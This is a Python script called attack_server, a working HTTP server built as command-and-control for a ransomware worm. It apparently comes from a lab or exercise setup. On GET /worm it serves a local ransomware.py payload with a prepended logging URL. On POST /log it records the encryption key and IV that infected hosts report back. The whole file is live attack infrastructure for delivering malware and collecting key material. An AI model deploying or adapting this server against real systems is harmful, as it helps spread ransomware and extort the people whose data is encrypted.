#!/usr/bin/env python3
"""Usage: ./attack_server <Attacker port>"""
import errno
import json
import os
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer


class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt: str, *args) -> None:
        sys.stderr.write(f"[attack_server] {fmt % args}\n")

    def do_GET(self) -> None:  # noqa: N802
        if self.path.startswith("/worm"):
            host = self.headers.get("Host", "127.0.0.1:9")
            if "://" in self.path:
                pass
            log_url = f"http://{host.split('/')[0]}/log"
            worm_path = "/app/ransomware.py"
            with open(worm_path, "r", encoding="utf-8") as f:
                body = f.read()
            preamble = (
                "import os\n"
                f"os.environ.setdefault('CSC_LOG_URL', {json.dumps(log_url)})\n"
            )
            data = (preamble + "\n" + body).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/x-python; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return
        self.send_error(404)

    def do_POST(self) -> None:  # noqa: N802
        if self.path.startswith("/log"):
            ln = int(self.headers.get("Content-Length", "0"))
            raw = self.rfile.read(ln) if ln > 0 else b""
            try:
                obj = json.loads(raw.decode("utf-8"))
                key = obj.get("key", "")
                iv = obj.get("iv", "")
                print(f"KEY_SERVER_LOG key={key} iv={iv}", flush=True)
            except Exception as e:
                print(f"[attack_server] bad log body: {e}", flush=True)
            self.send_response(200)
            self.end_headers()
            return
        self.send_error(404)


def main() -> int:
    if len(sys.argv) != 2:
        print("Usage: ./attack_server <Attacker port>", file=sys.stderr)
        return 1
    port = int(sys.argv[1])
    HTTPServer.allow_reuse_address = True
    try:
        server = HTTPServer(("0.0.0.0", port), Handler)
    except OSError as e:
        if e.errno in (errno.EADDRINUSE, 98):
            print(
                f"Port {port} is already in use. "
                f"Stop the old server (e.g. `pkill -f attack_server` or `fuser -k {port}/tcp`) "
                f"or pick another port.",
                file=sys.stderr,
            )
            return 1
        raise
    print(f"[attack_server] listening on 0.0.0.0:{port}", flush=True)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    server.server_close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
